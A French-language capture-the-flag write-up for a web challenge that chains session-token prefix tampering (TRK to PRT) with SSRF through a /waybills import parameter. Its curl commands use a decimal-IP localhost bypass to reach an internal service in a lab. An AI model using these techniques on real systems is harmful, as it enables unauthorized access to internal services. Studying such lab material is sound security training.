# Last Departure (Northline) : Q4 · WINDOW (30 pts)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5AA6161D9829FF5F`
> Repository: DazBot13-boopt/hackerlab-benin-2026-wu
> Original path: northline/04-window.md
> Source: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/northline/04-window.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Hackerlab Benin 2026 Wu
**Difficulty:** 

## Description

Chaîne SSRF classique : le reçu Northline fournit un token TRK... En changeant le préfixe en PRT., on devient partenaire. /waybills importe une URL arbitraire → SSRF vers le service Dispatch interne (bind local). Décimal IP bypass → /api/operations/.../assignments donne la fenêtre. Flag (format) : <REDACTED_FLAG> (plusieurs formats acceptés).

## Concept

Chaîne SSRF classique : le reçu Northline fournit un token TRK... En changeant le préfixe en PRT., on devient partenaire. /waybills importe une URL arbitraire → SSRF vers le service Dispatch interne (bind local). Décimal IP bypass → /api/operations/.../assignments donne la fenêtre. Flag (format) : <REDACTED_FLAG> (plusieurs formats acceptés).

## Objective

Reproduce the documented solution for Last Departure (Northline) : Q4 · WINDOW (30 pts) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Portail partenaire
- SSRF vers Dispatch
- SSRF vers Dispatch (command 2)
- Pivot sur l'opération

## Tools

curl

## Phases

### analysis: Portail partenaire

Le reçu PDF contient un QR code : La doc interne (/documentation) précise le format ... Préfixe PRT = partenaire : → session Skarvik Marine Services.

```bash
curl -c cookies -X POST http://172.28.X.2:8080/login \
  --data-urlencode 'code=PRT.89a68c336ddecef271c90619.6d138d274ad90be7c290bdf3035cc96e'
```

**Expected:** TRK.89a68c336ddecef271c90619.6d138d274ad90be7c290bdf3035cc96e

### analysis: SSRF vers Dispatch

/waybills importe une URL via le param source_url. Le filtre anti-localhost se contourne avec la représentation décimale : Le service Dispatch tourne sur le port 8081 et expose :

Documented artifact:
127.0.0.1 == 2130706433

### analysis: SSRF vers Dispatch (command 2)

/waybills importe une URL via le param source_url. Le filtre anti-localhost se contourne avec la représentation décimale : Le service Dispatch tourne sur le port 8081 et expose :

Documented artifact:
GET /api/shipments/
GET /api/operations/
GET /api/operations//assignments
GET /flag

### lateral_movement: Pivot sur l'opération

Deux assignments :

```bash
curl -b cookies -X POST http://172.28.X.2:8080/waybills \
  --data-urlencode 'source_url=http://2130706433:8081/api/shipments/NL-24-7K42'
# → {"operation":"OP-24-7319", ...}

curl -b cookies -X POST http://172.28.X.2:8080/waybills \
  --data-urlencode 'source_url=http://2130706433:8081/api/operations/OP-24-7319/assignments'
```

**Expected:** {"id":"ASG-310", "status":"cancelled", ...}
{"id":"ASG-318", "status":"active",
 "meeting_point":"Hangar C4 : quai de service nord",
 "vehicle":"Fourgon bleu nuit",
 "registration":"NV-482-KR",
 "support_id":"NV-USB-84F2",
 "time_start":"2024-11-03T22:10:00+00:00",
 "time_end"  :"2024-11-03T22:25:00+00:00"}

## Source

- Repository: `DazBot13-boopt/hackerlab-benin-2026-wu`
- Path: `northline/04-window.md`
- Commit: `facce28709e521f4750037cadaaef9d6356eb723`
- URL: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/northline/04-window.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
